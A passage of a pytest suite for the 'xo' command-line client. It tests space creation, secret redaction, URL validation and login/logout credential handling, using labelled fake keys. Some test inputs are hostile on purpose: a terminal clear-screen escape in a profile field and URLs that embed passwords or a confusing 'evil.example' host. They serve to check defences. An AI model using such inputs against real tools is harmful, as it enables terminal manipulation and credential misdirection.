        cli.main(["--help"])
    out = capsys.readouterr().out
    for name in ("spaces", "me", "create"):
        assert f"\n    {name}" in out
    assert "\n    user-metadata" not in out
    for kind in names.SPACE_KINDS:
        assert f"\n    {kind} " not in out
    with pytest.raises(SystemExit):
        cli.main(["create", "space", "--help"])
    out = capsys.readouterr().out
    for kind in names.SPACE_KINDS:
        assert f"\n    {kind}" in out


@pytest.mark.parametrize("kind", names.SPACE_KINDS)
def test_the_old_create_commands_say_what_replaced_them(core, capsys, kind):
    code, out, err = run(capsys, kind, "--name", "my-space", "--providers-anthropic-api-key", ANTHROPIC)
    assert code == 1 and out == "" and core.requests == []
    assert err == (f"xo: xo {kind} is now xo create space NAME {kind} [flags]; NAME is the space's name on XO "
                   "and in your spaces, so leave out --name\n")


def test_a_create_names_the_space_once(core, capsys):
    core.route("POST", "/me/spaces", status=200,
               body={"success": True, "data": {"space": {"name": "my-codex"}, "xo": {"id": "s1"}}})
    code, out, err = run(capsys, *space("codex", "my-codex"), "--volume-size", "20")
    assert code == 0 and json.loads(out)["data"]["xo"]["id"] == "s1"
    assert err == (f"xo: POST {core.base}/me/spaces\n"
                   "xo: the new space gets a copy of this API key (as xo_api_key)\n")
    assert core.requests[0]["body"] == {"kind": "codex", "name": "my-codex",
                                        "body": {"name": "my-codex", "volumeSize": 20}}


@pytest.mark.parametrize("argv", [["--name", "other"], ["--data", '{"name": "other"}']])
def test_a_create_takes_its_name_only_from_name(core, capsys, argv):
    assert _refused(capsys, *space("codex"), "--volume-size", "20", *argv) and core.requests == []


def test_nested_flags_build_enabled_objects(core, capsys):
    code, out, _ = run(capsys, *space("openclaw"), "--volume-size", "20",
                       "--providers-anthropic-api-key", "sk-ant-x",
                       "--notification-channels-slack-bot-token", "xoxb-1",
                       "--notification-channels-slack-app-token", "xapp-1", "--dry-run", "--show-secrets")
    assert code == 0
    assert json.loads(out)["body"]["body"] == {
        "name": "c", "volumeSize": 20,
        "providers": {"anthropic": {"apiKey": "sk-ant-x", "enabled": True}},
        "notificationChannels": {"slack": {"botToken": "xoxb-1", "appToken": "xapp-1", "enabled": True}}}
    assert core.requests == []


def test_an_explicit_enabled_wins_over_the_default(core, capsys):
    code, out, _ = run(capsys, *space("xo-cowork"), "--volume-size", "20",
                       "--providers-openai-enabled", "false", "--providers-openai-api-key", "k", "--dry-run",
                       "--show-secrets")
    assert json.loads(out)["body"]["body"]["providers"] == {"openai": {"enabled": False, "apiKey": "k"}}


def test_required_objects_name_their_flags(core, capsys):
    err = run(capsys, *space("openclaw"), "--volume-size", "20")[2]
    # The key and token flags, since an object with only "enabled" is refused by the server (R6-N3).
    assert err.startswith("xo: create space openclaw needs one of --providers-anthropic-api-key, --providers-openai-api-key, "
                          "--providers-openrouter-api-key, one of --notification-channels-telegram-bot-token,")
    assert core.requests == []


def test_a_nested_flag_needs_its_parent_to_be_an_object(core, capsys):
    err = run(capsys, *space("hermes"), "--volume-size", "20", "--data", '{"providers": 1}',
              "--providers-openai-api-key", "k")[2]
    assert "needs providers to be a JSON object" in err


def test_hermes_has_no_whatsapp_flag(core, capsys):
    assert "unrecognized arguments" in _argparse_err(
        capsys, *space("hermes"), "--volume-size", "20", "--notification-channels-whatsapp-creds", "x")


def test_get_a_space(core, capsys):
    core.route("GET", "/api/core/v1/spaces/s1", body={"success": True, "data": {"spaceName": "c"}})
    code, out, _ = run(capsys, "spaces", "--space-id", "s1")
    assert code == 0 and json.loads(out)["data"]["spaceName"] == "c"


def test_a_422_shows_the_servers_error(core, capsys):
    core.route("POST", "/me/spaces", status=422,
               body={"success": False, "error": "volumeSize: Invalid input"})
    err = run(capsys, *space("codex"), "--volume-size", "2")[2]
    assert err.endswith("HTTP 422: volumeSize: Invalid input\n")


# --- audit round 6 -------------------------------------------------------------------------------
ANTHROPIC = "sk-ant-FAKE-r6-Anthropic-0123456789abcdef"
TELEGRAM = "123456789:AAFAKEr6TelegramToken_0123456789ab"
COWORK_SECRETS = {
    "--providers-anthropic-api-key": ANTHROPIC,
    "--providers-openai-api-key": "sk-proj-FAKE-r6-openai-0123456789",
    "--providers-openrouter-api-key": "sk-or-v1-" + "ab" * 32,
    "--notification-channels-telegram-bot-token": TELEGRAM,
    "--notification-channels-whatsapp-creds": "FAKE-r6-whatsapp-creds-0123456789",
    "--notification-channels-slack-bot-token": "xoxb-FAKE-r6-0123456789",
    "--notification-channels-slack-app-token": "xapp-FAKE-r6-0123456789",
}


def _cowork(*extra: str) -> list[str]:
    argv = [*space("xo-cowork"), "--volume-size", "20"]
    for flag, value in COWORK_SECRETS.items():
        argv += [flag, value]
    return argv + list(extra)


def test_a_dry_run_hides_provider_keys_and_bot_tokens(core, capsys):
    code, out, _ = run(capsys, *_cowork("--dry-run"))
    assert code == 0 and not any(v in out for v in COWORK_SECRETS.values())
    body = json.loads(out)["body"]["body"]
    assert body["providers"]["anthropic"] == {"apiKey": "<hidden>", "enabled": True}
    assert body["notificationChannels"]["slack"]["appToken"] == "<hidden>"
    out = run(capsys, *_cowork("--dry-run", "--show-secrets"))[1]
    assert all(v in out for v in COWORK_SECRETS.values())
    # An empty key (XO's default Anthropic key on claude-code) is not a secret to hide.
    out = run(capsys, *space("claude-code"), "--volume-size", "20", "--providers-anthropic-api-key", "",
              "--dry-run")[1]
    assert json.loads(out)["body"]["body"]["providers"]["anthropic"]["apiKey"] == ""
    assert core.requests == []


def test_secrets_from_data_and_field_are_hidden_too(core, capsys, tmp_path):
    f = tmp_path / "body.json"
    f.write_text(json.dumps({"name": "c", "volumeSize": 20, "providers": {"anthropic": {"enabled": True,
                                                                                        "apiKey": ANTHROPIC}}}))
    out = run(capsys, *space("hermes"), "--data", f"@{f}", "--field",
              'notificationChannels={"telegram": {"enabled": true, "botToken": "%s"}}' % TELEGRAM, "--dry-run")[1]
    assert ANTHROPIC not in out and TELEGRAM not in out and out.count("<hidden>") == 2
    out = run(capsys, "call", "create_hermes", "--data", f"@{f}", "--dry-run")[1]
    assert ANTHROPIC not in out and "<hidden>" in out
    out = run(capsys, "api", "POST", "/hermes", "--data", f"@{f}", "--dry-run")[1]
    assert ANTHROPIC not in out and "<hidden>" in out


@pytest.mark.parametrize("status", [201, 401, 422, 500])
def test_a_response_that_echoes_a_secret_is_redacted(core, capsys, status):
    echo = f"rejected {ANTHROPIC}; telegram {TELEGRAM}; key {KEY}"
    body = {"success": True, "data": {"note": echo}} if status == 201 else {"success": False, "error": echo}
    core.route("POST", "/me/spaces", status=status, body=body)
    code, out, err = run(capsys, *space("openclaw"), "--volume-size", "20",
                         "--providers-anthropic-api-key", ANTHROPIC,
                         "--notification-channels-telegram-bot-token", TELEGRAM)
    assert ANTHROPIC not in out + err and TELEGRAM not in out + err
    assert (out if status == 201 else err).count("<redacted>") == 3
    # The same through `xo api`, which finds the operation in the spec.
    code, out, err = run(capsys, "api", "POST", "/openclaw", "--data", json.dumps(core.requests[0]["body"]["body"]))
    assert ANTHROPIC not in out + err and TELEGRAM not in out + err


def test_api_hides_the_secrets_of_the_operation_it_matches(core, capsys):
    core.route("POST", "/api/core/v1/openclaw", status=422, body={"success": False, "error": f"bad {ANTHROPIC}"})
    body = {"name": "c", "volumeSize": 20, "providers": {"anthropic": {"enabled": True, "apiKey": ANTHROPIC}}}
    code, out, err = run(capsys, "api", "POST", "/openclaw", "--data", json.dumps(body))
    assert code == 1 and ANTHROPIC not in err and "bad <redacted>" in err


def test_a_secret_in_an_argparse_error_is_hidden(core, capsys):
    err = _argparse_err(capsys, *space("hermes"), "--volume-size", "20",
                        "--notification-channels-whatsapp-creds", "FAKE-r6-whatsapp-creds-0123456789")
    assert "whatsapp-creds-0123456789" not in err and "<hidden>" in err


def test_creates_that_store_the_key_say_so(core, capsys):
    core.route("POST", "/me/spaces", body={"success": True, "data": {"space": {"name": "c"}, "xo": {"id": "n"}}})
    err = run(capsys, *space("nebius-openclaw"), "--token-factory-api-key", "tf-FAKE-0123456789")[2]
    assert "copy of this API key" not in err
    err = run(capsys, *space("codex"), "--volume-size", "20", "--dry-run")[2]
    assert "xo: the new space gets a copy of this API key (as xo_api_key)" in err
    for command in ("claude-code", "codex", "antigravity", "hermes", "openclaw", "xo-cowork"):
        with pytest.raises(SystemExit):
            cli.main([*space(command), "--help"])
        assert "copy of this API key" in " ".join(capsys.readouterr().out.split())
    with pytest.raises(SystemExit):
        cli.main([*space("nebius-openclaw"), "--help"])
    assert "copy of this API key" not in " ".join(capsys.readouterr().out.split())


@pytest.mark.parametrize("argv, hint", [
    (["--field", f"providers.anthropic.apiKey={ANTHROPIC}"], "did you mean --providers-anthropic-api-key?"),
    (["--field", 'notificationChannel={"telegram": {"enabled": true}}'], "did you mean 'notificationChannels'?"),
    (["--data", '{"volumesize": 30}'], "did you mean 'volumeSize'?"),
])
def test_an_unknown_top_level_field_is_refused(core, capsys, argv, hint):
    code, _, err = run(capsys, *space("hermes"), "--volume-size", "20", *argv)
    assert code == 1 and hint in err and ANTHROPIC not in err
    assert core.requests == []
    assert "xo api sends any body" in err


def test_a_secret_flag_reads_dash_from_stdin(core, capsys, monkeypatch):
    import io
    monkeypatch.setattr("sys.stdin", io.StringIO(ANTHROPIC + "\n"))
    out = run(capsys, *space("claude-code"), "--volume-size", "20", "--providers-anthropic-api-key", "-",
              "--dry-run", "--show-secrets")[1]
    assert json.loads(out)["body"]["body"]["providers"]["anthropic"]["apiKey"] == ANTHROPIC
    monkeypatch.setattr("sys.stdin", io.StringIO(""))
    err = run(capsys, *space("claude-code"), "--volume-size", "20", "--providers-anthropic-api-key", "-",
              "--dry-run")[2]
    assert "read nothing from stdin" in err
    err = run(capsys, "--api-key", "-", *space("claude-code"), "--volume-size", "20",
              "--providers-anthropic-api-key", "-")[2]
    assert "all read stdin" in err and core.requests == []


def test_a_create_that_times_out_may_have_happened(core, capsys):
    import threading
    import time
    done = threading.Event()
    core.route("POST", "/me/spaces", status=201,
               body=lambda req: time.sleep(1.5) or done.set() or {})
    err = run(capsys, "--timeout", "0.3", *space("codex"), "--volume-size", "20")[2]
    assert "the request may have been received, so check before you retry" in err
    assert len(core.requests) == 1
    assert done.wait(5)  # the slow handler finishes inside this test, not during a later one


def test_an_interrupted_create_may_have_happened(core, capsys, monkeypatch):
    def interrupt(*a, **k):
        raise KeyboardInterrupt
    monkeypatch.setattr("urllib.request.OpenerDirector.open", interrupt)
    code, _, err = run(capsys, *space("codex"), "--volume-size", "20")
    assert code == 130 and err.endswith("xo: interrupted; the request may have been received, so check before you retry\n")
    code, _, err = run(capsys, "spaces", "--space-id", "s1")
    assert code == 130 and err == "xo: interrupted\n"


def test_yes_exists_only_where_a_delete_can_be_sent(core, capsys):
    assert "unrecognized arguments: --yes" in _argparse_err(capsys, *space("codex"), "--volume-size", "20",
                                                            "--yes")
    assert "unrecognized arguments: --yes" in _argparse_err(capsys, "spaces", "--space-id", "s1", "--yes")


def test_a_flag_wins_over_the_same_field_in_data(core, capsys):  # M5
    data = {"providers": {"openai": {"enabled": True, "apiKey": "A-from-data"}, "anthropic": {"enabled": False}}}
    out = run(capsys, *space("xo-cowork"), "--volume-size", "20", "--data", json.dumps(data),
              "--providers-openai-api-key", "B-from-flag", "--dry-run", "--show-secrets")[1]
    assert json.loads(out)["body"]["body"]["providers"] == {"openai": {"enabled": True, "apiKey": "B-from-flag"},
                                                    "anthropic": {"enabled": False}}


def test_two_providers_keep_their_own_keys(core, capsys):  # M15
    out = run(capsys, *space("hermes"), "--volume-size", "20", "--providers-anthropic-api-key", "AAAA1",
              "--providers-openai-api-key", "BBBB2", "--dry-run", "--show-secrets")[1]
    assert json.loads(out)["body"]["body"]["providers"] == {"anthropic": {"apiKey": "AAAA1", "enabled": True},
                                                    "openai": {"apiKey": "BBBB2", "enabled": True}}


def test_bodies_nest_three_deep_and_a_dotted_name_is_its_own_field(fake, capsys, monkeypatch, tmp_path):
    deep = {"type": "object", "properties": {"b": {"type": "object", "properties": {"c": {
        "type": "object", "properties": {"d": {"type": "string"}, "e": {"type": "boolean", "default": True}}},
        "f": {"type": "boolean", "default": True}}}}}
    monkeypatch.setenv("XO_SPEC", _spec(tmp_path, {"/e": {"post": {"requestBody": {"content": {
        "application/json": {"schema": {"type": "object", "properties": {
            "a": deep, "x.y": {"type": "string"},
            "x": {"type": "object", "properties": {"y": {"type": "string"}}},
            "top": {"type": "string", "default": "t"}}}}}}}}}))
    # a.b.c is the third level: one JSON flag, with its sibling's default; no top-level default.
    out = run(capsys, "e", "--a-b-c", '{"d": "1"}', "--x-y", "1", "--x-y-param", "2", "--dry-run")[1]
    assert json.loads(out)["body"] == {"a": {"b": {"c": {"d": "1"}, "f": True}}, "x.y": "1", "x": {"y": "2"}}
    assert "unrecognized" in _argparse_err(capsys, "e", "--a-b-c-d", "1")


def test_required_fields_come_from_all_of_too(fake, capsys, monkeypatch, tmp_path):  # M13
    monkeypatch.setenv("XO_SPEC", _spec(tmp_path, {"/e": {"post": {"requestBody": {"required": True, "content": {
        "application/json": {"schema": {"allOf": [
            {"type": "object", "required": ["n"], "properties": {"n": {"type": "string"}}},
            {"type": "object", "properties": {"m": {"type": "string"}}}]}}}}}}}))
    err = run(capsys, "e", "--m", "1", "--dry-run")[2]
    assert err == "xo: e needs --n\n"


def test_only_near_misses_of_a_flag_are_shown(core, capsys):  # R5-N1, R5-N3
    long_word = "--0123456789abcdef0123456789abcdef0123"
    err = _argparse_err(capsys, *space("codex"), long_word)
    assert long_word not in err and "--<hidden>" in err
    err = _argparse_err(capsys, *space("openclaw"), "--providers_anthropic_api_key", ANTHROPIC)
    assert "--providers_anthropic_api_key <hidden>" in err and ANTHROPIC not in err


# --- xo server routes (xo serve): me and user-metadata -------------------------------------------

@pytest.fixture
def xs(core, monkeypatch):
    """The fake API standing in for an xo server: /me and /user-metadata at its root."""
    return core


def test_me_goes_to_the_xo_server_and_prints_one_profile(xs, capsys):
    xs.route("GET", "/me", body={"success": True, "data": {
        "id": "user_1", "createdAt": 1, "privateMetadata": {"tier": "\x9b2J", "note": KEY},
        "publicMetadata": {"plan": "pro"}, "email": "sam@example.com", "imageUrl": "https://img.example/s",
        "username": "sam", "extra": True}})
    code, out, _ = run(capsys, "me")
    assert code == 0 and xs.requests[0]["headers"]["Authorization"] == f"Bearer {KEY}"
    assert KEY not in out and "\x9b" not in out and "\\u009b2J" in out
    profile = json.loads(out)
    assert list(profile) == ["xo"]
    assert list(profile["xo"]) == ["username", "imageUrl", "email", "id", "createdAt", "extra",
                                   "public_data", "private_data"]
    assert profile["xo"]["public_data"] == {"plan": "pro"} and profile["xo"]["private_data"]["tier"] == "\x9b2J"


def test_me_from_an_older_server_has_no_empty_buckets(xs, capsys):
    xs.route("GET", "/me", body={"success": True, "data": {"id": "user_1", "username": "sam"}})
    code, out, _ = run(capsys, "me")
    assert code == 0 and json.loads(out) == {"xo": {"username": "sam", "id": "user_1"}}


def test_a_failed_me_is_shown_as_it_came(xs, capsys):
    xs.route("GET", "/me", status=404, body={"success": False, "error": "Account not found"})
    code, _, err = run(capsys, "me")
    assert code != 0 and "Account not found" in err


def test_projects_lists_from_the_xo_server(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["a", "b"]}})
    code, out, _ = run(capsys, "projects")
    assert code == 0 and json.loads(out) == [{"name": "a"}, {"name": "b"}]
    assert xs.requests[0]["headers"]["Authorization"] == f"Bearer {KEY}"


def test_projects_add_sends_only_the_name(xs, capsys):
    xs.route("POST", "/me/projects", body={"success": True, "data": {"projects": ["a", "new one"]}})
    code, out, _ = run(capsys, "projects", "add", "new one")
    assert code == 0 and json.loads(out) == [{"name": "a"}, {"name": "new one"}]
    assert [(r["method"], r["path"]) for r in xs.requests] == [("POST", "/me/projects")]
    assert xs.requests[0]["body"] == {"name": "new one"}


def test_projects_from_an_older_server_says_so(xs, capsys):
    xs.route("GET", "/me/projects", status=404, body={"success": False, "error": "Not found"})
    code, _, err = run(capsys, "projects")
    assert code == 1 and "Not found" in err


def test_the_url_must_be_https(core, capsys, monkeypatch):
    monkeypatch.setenv("XO_URL", "http://xo-server.example")
    code, _, err = run(capsys, "me")
    assert code == 1 and core.requests == []
    assert err.startswith("xo: XO_URL must be an https:// address (or http:// to localhost)")
    code, _, err = run(capsys, "me", "--url", "http://10.1.1.1")
    assert code == 1 and err.startswith("xo: --url must be an https:// address")


@pytest.mark.parametrize("url", ["https://sam:hunter2@xo.example", "https://sam:hun?ter2@xo.example",
                                 "https://sam:hun/ter2@xo.example", "https://sam:hun#ter2@xo.example",
                                 "https://xo.example/?a=b@c", "//sam:hunter2@xo.example", "https://u:p@x.dev"])
def test_a_user_or_password_is_refused_and_nothing_of_the_url_is_repeated(core, capsys, url):
    code, _, err = run(capsys, "me", "--url", url)
    assert code == 1 and core.requests == []
    assert err.startswith("xo: --url must ") and err.endswith("it is not shown\n")
    assert "hunter2" not in err and "hun" not in err and "sam" not in err and "u:p" not in err


@pytest.mark.parametrize("url", ["https://[::1]@evil.example", "https://[::1", "https://[xo.example]"])
def test_a_malformed_bracketed_host_is_refused_cleanly(core, capsys, url):
    code, _, err = run(capsys, "me", "--url", url)
    assert code == 1 and core.requests == [] and "unexpected" not in err
    assert err.startswith("xo: --url is not a valid address") or err.startswith("xo: --url must ")


def test_an_at_sign_in_the_path_is_fine():
    app = "https://xo.example/@alice/ws.main/apps/xo-cowork"
    assert xo_url(app) == app


@pytest.mark.parametrize("names", [("XO_BASE_URL",), ("XO_SERVER_URL",), ("XO_BASE_URL", "XO_SERVER_URL")])
def test_the_old_url_variables_are_refused_not_ignored(core, capsys, monkeypatch, names):
    monkeypatch.delenv("XO_URL", raising=False)
    for name in names:
        monkeypatch.setenv(name, "http://127.0.0.1:3000/api/core/v1")
    code, _, err = run(capsys, *space("codex"), "--volume-size", "20", "--dry-run")
    assert code == 1 and core.requests == []
    assert err.startswith(f"xo: {' and '.join(names)} ") and "no longer read; set XO_URL" in err
    monkeypatch.setenv("XO_URL", core.base)  # with XO_URL set, the old ones no longer matter
    assert run(capsys, *space("codex"), "--volume-size", "20", "--dry-run")[0] == 0


def test_core_commands_go_under_the_core_path(xs, capsys):
    xs.route("GET", "/api/core/v1/spaces/s1", body={"success": True, "data": {}})
    assert run(capsys, "spaces", "--space-id", "s1")[0] == 0
    assert xs.requests[0]["path"] == "/api/core/v1/spaces/s1"


def test_user_metadata_is_not_a_command_any_more(xs, capsys):
    code, _, err = run(capsys, "user-metadata", "get", "--user-id", "u")
    assert code == 1 and err == "xo: xo user-metadata is gone; xo me shows your own profile and metadata\n"
    assert xs.requests == []


def test_an_empty_path_parameter_is_refused(xs, capsys):  # B-N4
    code, _, err = run(capsys, "spaces", "--space-id", "")
    assert code != 0 and xs.requests == []
    assert err == "xo: --space-id can't be empty\n"


def test_a_secret_with_a_space_is_redacted_in_its_form_encoded_form():  # #8 audit nit
    import urllib.parse
    from xo.client import redact
    secret = "bot token with spaces"
    for form in (secret, urllib.parse.quote_plus(secret), urllib.parse.quote(secret)):
        assert redact(f"x {form} y", secret) == "x <redacted> y", form


# --- xo login and xo logout ------------------------------------------------------------------------

ME = {"success": True, "data": {"id": "user_1", "username": "sam", "firstName": "Sam", "lastName": "Lee"}}
PROBE = "/api/core/v1/spaces/00000000-0000-0000-0000-000000000000"


def sent(fake) -> list[dict]:
    """What reached the fake xo server besides the keyless /config and /login, which xo login always asks."""
    assert all("Authorization" not in r["headers"] for r in fake.requests if r["path"] in ("/config", "/login"))
    return [r for r in fake.requests if r["path"] not in ("/config", "/login")]


@pytest.fixture
def login(xs, monkeypatch):
    """xo login against the fake xo server, with no key in the environment and one typed in."""
    monkeypatch.delenv("XO_API_KEY")
    xs.route("GET", PROBE, status=404, body={"success": False, "error": "Space not found"})
    xs.route("GET", "/me", body=ME)

    def typed(text: str = KEY + "\n") -> None:
        import io
        monkeypatch.setattr("sys.stdin", io.StringIO(text))
    typed()
    xs.typed = typed
    return xs


def test_login_checks_the_key_then_saves_it_private(login, capsys, config_home):
    import os
    import stat
    code, out, err = run(capsys, "login")
    assert code == 0 and out == ""
    # XO takes the key, then whose it is, then the hub (none on this server: nothing said)
    assert [r["path"] for r in sent(login)] == [PROBE, "/me", "/me/hub"]
    assert all(r["headers"]["Authorization"] == f"Bearer {KEY}" for r in sent(login))
    assert "xo: me: logged in as sam (user_1); key and URL saved to" in err
    assert f"xo: checking the key with XO through {login.base} ...\n" in err
    saved = config_home / "xo" / "credentials"
    assert f"key and URL saved to {saved}" in err
    assert json.loads(saved.read_text()) == {"url": login.base, "key": KEY}
    assert stat.S_IMODE(os.stat(saved).st_mode) == 0o600
    assert stat.S_IMODE(os.stat(saved.parent).st_mode) == 0o700
    assert sorted(p.name for p in saved.parent.iterdir()) == ["credentials", "services"]  # no temp file left
    assert stat.S_IMODE(os.stat(saved.parent / "services").st_mode) == 0o600


def test_later_commands_use_the_saved_key(login, capsys):
    assert run(capsys, "login")[0] == 0
    login.route("GET", "/me", body=ME)
    assert run(capsys, "me")[0] == 0
    assert sent(login)[-1]["headers"]["Authorization"] == f"Bearer {KEY}"


def test_the_variable_wins_over_the_saved_key(login, capsys, monkeypatch):
    assert run(capsys, "login")[0] == 0
    monkeypatch.setenv("XO_API_KEY", "ak_from_variable")
    assert run(capsys, "me")[0] == 0
    assert sent(login)[-1]["headers"]["Authorization"] == "Bearer ak_from_variable"


def test_login_says_when_the_variable_hides_the_saved_key(login, capsys, monkeypatch):
    monkeypatch.setenv("XO_API_KEY", "ak_from_variable")
    code, _, err = run(capsys, "login")
    assert code == 0 and "XO_API_KEY is set in this terminal and is used instead" in err
    assert sent(login)[0]["headers"]["Authorization"] == f"Bearer {KEY}"  # the typed key is checked
    assert "ak_from_variable" not in err


def test_a_refused_key_is_not_saved(login, capsys, config_home):
    login.route("GET", PROBE, status=401, body={"error": "Invalid API key"})
    code, _, err = run(capsys, "login")
    assert code == 1 and [r["path"] for r in sent(login)] == [PROBE]
    assert f"xo: logging in to {login.base}; the key will only ever be sent there\n" in err
    assert f"xo: me: failed: GET {PROBE}: HTTP 401 (check the API key): Invalid API key; nothing saved\n" in err
    assert not (config_home / "xo" / "credentials").exists()


@pytest.mark.parametrize("status,body", [(404, {"error": "Not found"}), (403, {"error": "Space not found"}),
                                         (502, {"error": "XO did not answer"}), (404, None)])
def test_only_xos_space_not_found_counts_as_a_working_key(login, capsys, config_home, status, body):
    login.route("GET", PROBE, status=status, body=body)  # an xo server that does not pass it on, say
    code, _, err = run(capsys, "login")
    assert code == 1 and "nothing saved" in err
    assert not (config_home / "xo" / "credentials").exists()


def test_a_server_without_the_forwarding_is_named_at_login(login, capsys):
    login.route("GET", PROBE, status=404, body={"success": False, "error": "Not found"})
    code, _, err = run(capsys, "login")
    assert code == 1 and (f": HTTP 404: Not found; the xo server at {login.base} does not pass the "
                          "core API on (is it up to date?); nothing saved\n") in err


def test_a_refused_key_leaves_the_old_saved_key(login, capsys, config_home):
    assert run(capsys, "login")[0] == 0
    login.route("GET", PROBE, status=401, body={"error": "Invalid API key"})
    login.typed("ak_another_key_1234\n")
    assert run(capsys, "login")[0] == 1
    assert json.loads((config_home / "xo" / "credentials").read_text())["key"] == KEY


def test_an_unreachable_server_saves_nothing(login, capsys, config_home, monkeypatch):
    monkeypatch.setenv("XO_URL", "http://127.0.0.1:9")
    code, _, err = run(capsys, "login")
    assert code == 1 and "could not reach" in err and "nothing saved" in err
    assert not (config_home / "xo" / "credentials").exists()


@pytest.mark.parametrize("status,body", [(401, {"error": "Invalid API key"}), (200, {"success": True}),
                                         (200, {"success": True, "data": "x"})])
def test_a_working_key_the_server_cannot_name_is_still_saved(login, capsys, config_home, status, body):
    login.route("GET", "/me", status=status, body=body)  # a development Clerk that does not know XO's key
    code, _, err = run(capsys, "login")
    assert code == 0 and "xo: me: logged in; the key works with XO;" in err
    assert json.loads((config_home / "xo" / "credentials").read_text())["key"] == KEY


@pytest.mark.parametrize("typed", ["sk_test_clerk_secret_1234", "sk-ant-api03-provider", "pk_live_x",
                                   "AK_upper_1234"])
def test_login_refuses_what_is_not_an_xo_key_before_sending_it(login, capsys, config_home, typed):
    login.typed(typed + "\n")
    code, _, err = run(capsys, "login")
    assert code == 1 and sent(login) == [] and typed not in err
    assert ("xo: me: failed: that is not an XO API key (those start with ak_); nothing sent or saved, "
            "and it is not shown\n") in err
    assert not (config_home / "xo").exists()


@pytest.mark.parametrize("text", ["\n", "", "   \n"])
def test_login_with_nothing_typed_saves_nothing(login, capsys, config_home, text):
    login.typed(text)
    code, _, err = run(capsys, "login")
    assert code == 1 and "xo: me: failed: no key entered; nothing saved\n" in err and sent(login) == []
    assert not (config_home / "xo").exists()


def test_login_refuses_a_bad_key_without_showing_it(login, capsys, config_home):
    login.typed("ak_bad key\"<>\n")
    code, _, err = run(capsys, "login")
    assert code == 1 and sent(login) == [] and "bad" not in err
    assert "the key entered holds characters an API key cannot have" in err
    assert not (config_home / "xo").exists()


def test_login_takes_no_key_flag(login, capsys):
    code, _, err = run(capsys, "--api-key", "ak_typed_on_the_line", "login")
    assert code == 1 and sent(login) == []
    assert err == "xo: xo login asks for the key itself; leave out --api-key\n"
    with pytest.raises(SystemExit):
        cli.main(["login", "--api-key", "ak_typed_on_the_line"])
    assert "ak_typed_on_the_line" not in capsys.readouterr().err and sent(login) == []


def test_login_never_prints_the_key_even_in_the_name(login, capsys):
    login.route("GET", "/me", body={"success": True, "data": {"id": "user_1", "username": KEY}})
    code, _, err = run(capsys, "login")  # run() asserts the key is not in the output
    assert code == 0 and "logged in as <redacted> (user_1)" in err


def test_login_uses_the_name_when_there_is_no_username(login, capsys):
    login.route("GET", "/me", body={"success": True, "data": {"id": "user_1", "firstName": "Sam"}})
    assert "logged in as Sam (user_1)" in run(capsys, "login")[2]


def test_a_saved_key_others_can_read_is_refused(login, capsys, config_home):
    import os
    assert run(capsys, "login")[0] == 0
    saved = config_home / "xo" / "credentials"
    os.chmod(saved, 0o644)
    code, _, err = run(capsys, "me")
    assert code == 1 and len(sent(login)) == 3  # only login's checks went out
    assert err == (f"xo: {saved} can be read by other users, so xo will not use it; run xo logout, "
                   "ask the XO team for a new key, then xo login\n")


def test_a_symlinked_saved_key_is_refused(login, capsys, config_home, tmp_path):
    other = tmp_path / "elsewhere"
    other.write_text(KEY + "\n")
    (config_home / "xo").mkdir(parents=True)
    (config_home / "xo" / "credentials").symlink_to(other)
    code, _, err = run(capsys, "me")
    assert code == 1 and sent(login) == [] and "cannot read" in err


def test_login_keeps_a_saved_key_that_still_works(login, capsys, config_home):
    assert run(capsys, "login")[0] == 0
    login.typed("")  # nothing to read: it must not ask
    code, _, err = run(capsys, "login")
    assert code == 0 and "xo: me: already logged in as sam (user_1); key saved for" in err
    assert "logging in to" not in err


def test_login_replaces_a_saved_key_that_stopped_working(login, capsys, config_home):
    assert run(capsys, "login")[0] == 0
    login.route("GET", PROBE, body=lambda r: (404, {"error": "Space not found"})
                if r["headers"]["Authorization"] == "Bearer ak_second_key_5678" else (401, {"error": "Invalid"}))
    login.typed("ak_second_key_5678\n")
    code, _, err = run(capsys, "login")
    assert code == 0 and err.count("xo: checking ") == 2
    assert err.index(f"xo: checking the saved key with XO through {login.base} ...") < err.index(
        f"xo: checking the key with XO through {login.base} ...")
    assert (config_home / "xo" / "credentials").read_text() == json.dumps({"url": login.base, "key": "ak_second_key_5678"}) + "\n"


def test_logout_deletes_the_saved_key(login, capsys, config_home):
    assert run(capsys, "login")[0] == 0
    saved = config_home / "xo" / "credentials"
    code, _, err = run(capsys, "logout")
    assert code == 0 and err == f"xo: me: deleted {saved}\n" and not saved.exists()
    assert not (config_home / "xo" / "services").exists()
    code, _, err = run(capsys, "logout")
    assert code == 0 and err == f"xo: me: no saved key at {saved}\n"
    code, _, err = run(capsys, "me")
    assert code == 1 and "no API key: run xo login" in err


def test_logout_says_the_variable_is_still_set(login, capsys, monkeypatch):
    monkeypatch.setenv("XO_API_KEY", "ak_from_variable")
    assert "XO_API_KEY is still set in this terminal" in run(capsys, "logout")[2]


@pytest.mark.parametrize("directory", [False, True])
def test_logout_handles_macos_directory_error_without_misclassifying_files(config_home, capsys, monkeypatch, directory):
    import errno
    from pathlib import Path

    path = config_home / "xo" / "credentials"
    path.parent.mkdir(parents=True)
    if directory:
        path.mkdir()
    else:
        path.write_text("SYNTHETIC unreadable login file")

    def refuse(self):
        raise PermissionError(errno.EPERM, "Operation not permitted")
    monkeypatch.setattr(Path, "unlink", refuse)
    code, _, err = run(capsys, "logout")
    assert code == 1 and path.exists()
    if directory:
        assert err == f"xo: {path} is a folder, not a file xo login wrote; remove it yourself\n"
    else:
        assert err == f"xo: cannot delete {path} (Operation not permitted)\n"


def test_the_config_folder_defaults_to_home(monkeypatch, tmp_path):
    from xo import client
    monkeypatch.delenv("XDG_CONFIG_HOME")
    monkeypatch.setenv("HOME", str(tmp_path))
    assert client.credentials_path() == tmp_path / ".config" / "xo" / "credentials"
    monkeypatch.setenv("XDG_CONFIG_HOME", "relative/path")  # the spec says ignore a relative one
    assert client.credentials_path() == tmp_path / ".config" / "xo" / "credentials"


def test_login_tightens_an_existing_xo_folder(login, capsys, config_home):
    import os
    import stat
    (config_home / "xo").mkdir(parents=True, mode=0o755)
    os.chmod(config_home / "xo", 0o755)
    assert run(capsys, "login")[0] == 0
    assert stat.S_IMODE(os.stat(config_home / "xo").st_mode) == 0o700


def test_a_folder_that_cannot_be_made_is_one_line(login, capsys, config_home):
    config_home.mkdir(parents=True)
    (config_home / "xo").write_text("a file where the folder goes")
    code, _, err = run(capsys, "login")
    assert code == 1 and f"xo: me: failed: cannot save the key to {config_home / 'xo' / 'credentials'} (" in err


def test_a_long_name_is_cut_after_the_key_is_redacted(login, capsys):
